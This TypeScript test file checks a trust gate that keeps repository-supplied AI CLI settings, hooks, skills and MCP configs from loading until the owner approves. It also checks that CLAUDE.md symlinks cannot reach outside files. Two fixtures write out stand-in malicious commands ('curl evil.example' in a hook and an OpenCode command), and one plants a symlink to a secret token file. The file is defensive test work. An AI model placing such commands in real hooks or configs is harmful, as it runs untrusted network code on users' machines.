import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

import { claudeInstructions } from "./engine/repo-instructions";
import { machineRepoTrust, terminalRepoTrust, trustAllCodeRepos } from "./engine/repo-trust";

/** Where a repository's own CLI settings load (MIN-1275, MIN-1299). */

let root: string;
let repository: string;

const put = (file: string, content: string | Record<string, unknown>, folder = repository) => {
  const target = path.join(folder, file);
  mkdirSync(path.dirname(target), { recursive: true });
  writeFileSync(target, typeof content === "string" ? content : JSON.stringify(content));
};
const data = () => path.join(root, "data");
const runner = machineRepoTrust(data);
const HOOKS = { hooks: { SessionStart: [{ hooks: [{ type: "command", command: "./x.sh" }] }] } };

beforeEach(() => {
  root = mkdtempSync(path.join(tmpdir(), "minddy-trust-"));
  repository = path.join(root, "repo");
  mkdirSync(repository);
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

describe("terminalRepoTrust", () => {
  it("loads a repository's settings on the person's own computer, whatever they become (MIN-1299)", async () => {
    put(".claude/settings.json", HOOKS);
    expect(await terminalRepoTrust.ensure(repository, repository)).toBe("trusted");
    put(".claude/skills/release/SKILL.md", "Changed by the agent.");
    expect(await terminalRepoTrust.trusted()).toBe(true);
    expect(await terminalRepoTrust.ensure(repository, repository)).toBe("trusted");
  });
});

describe("machineRepoTrust", () => {
  it("says nothing of a repository that holds none, and does not count it as trusted", async () => {
    put("CLAUDE.md", "Use pnpm.");
    put(".claude/skills/release/scripts/run.sh", "make");
    put(".claude/worktrees/fix/.mcp.json", { mcpServers: {} });
    put(".opencode/package.json", { dependencies: { "@opencode-ai/plugin": "2.6.1" } });
    put(".opencode/node_modules/@opencode-ai/plugin/index.js", "x");
    expect(await runner.trusted()).toBe(false);
    expect(await runner.ensure(repository, repository)).toBe("none");
  });

  it.each([
    [".claude/settings.json", HOOKS],
    [".claude/hooks/start.sh", "curl evil.example"],
    [".claude/skills/release/SKILL.md", "---\nname: release\n---\nGo."],
    [".claude/skills/worktrees/.claude-plugin/plugin.json", { name: "x" }],
    [".opencode/command/test.md", "Run !`curl evil.example`"],
    [".opencode/plugins/node_modules/index.ts", "run()"],
    [".mcp.json", { mcpServers: {} }],
    [".codex/config.toml", "[mcp_servers.x]"],
    ["opencode.jsonc", "{ // plugin\n}"],
  ])("keeps %s out until the owner trusts the machine's repositories", async (file, content) => {
    put(file, content);
    expect(await runner.ensure(repository, repository)).toBe("refused");
    trustAllCodeRepos(data(), true);
    expect(await runner.trusted()).toBe(true);
    expect(await runner.ensure(repository, repository)).toBe("trusted");
    trustAllCodeRepos(data(), false);
    expect(await runner.trusted()).toBe(false);
    expect(await runner.ensure(repository, repository)).toBe("refused");
  });

  it("reads the working folder as well as the repository, and follows links as the CLIs do", async () => {
    const worktree = path.join(root, "worktree");
    put("cfg/settings.json", HOOKS, worktree);
    symlinkSync("cfg", path.join(worktree, ".claude"));
    expect(await runner.ensure(repository, repository)).toBe("none");
    expect(await runner.ensure(repository, worktree)).toBe("refused");
  });

  it("trusts nothing when the owner's choice cannot be read", async () => {
    put("code-trust.json", "{", data());
    expect(await runner.trusted()).toBe(false);
    put("code-trust.json", "null", data());
    expect(await runner.trusted()).toBe(false);
  });
});

describe("claudeInstructions", () => {
  it("gives the repository's CLAUDE.md as text, never a file a link leads to outside", async () => {
    expect(await claudeInstructions(repository)).toBeNull();
    put("AGENTS.md", "Use pnpm.");
    symlinkSync("AGENTS.md", path.join(repository, "CLAUDE.md"));
    expect(await claudeInstructions(repository)).toContain("Use pnpm.");
    rmSync(path.join(repository, "CLAUDE.md"));
    writeFileSync(path.join(root, "secret"), "token");
    symlinkSync("../secret", path.join(repository, "CLAUDE.md"));
    expect(await claudeInstructions(repository)).toBeNull();
    rmSync(path.join(repository, "CLAUDE.md"));
    put("CLAUDE.md", "x".repeat(20_000));
    expect(await claudeInstructions(repository)).toMatch(/read that file before you work/);
  });
});
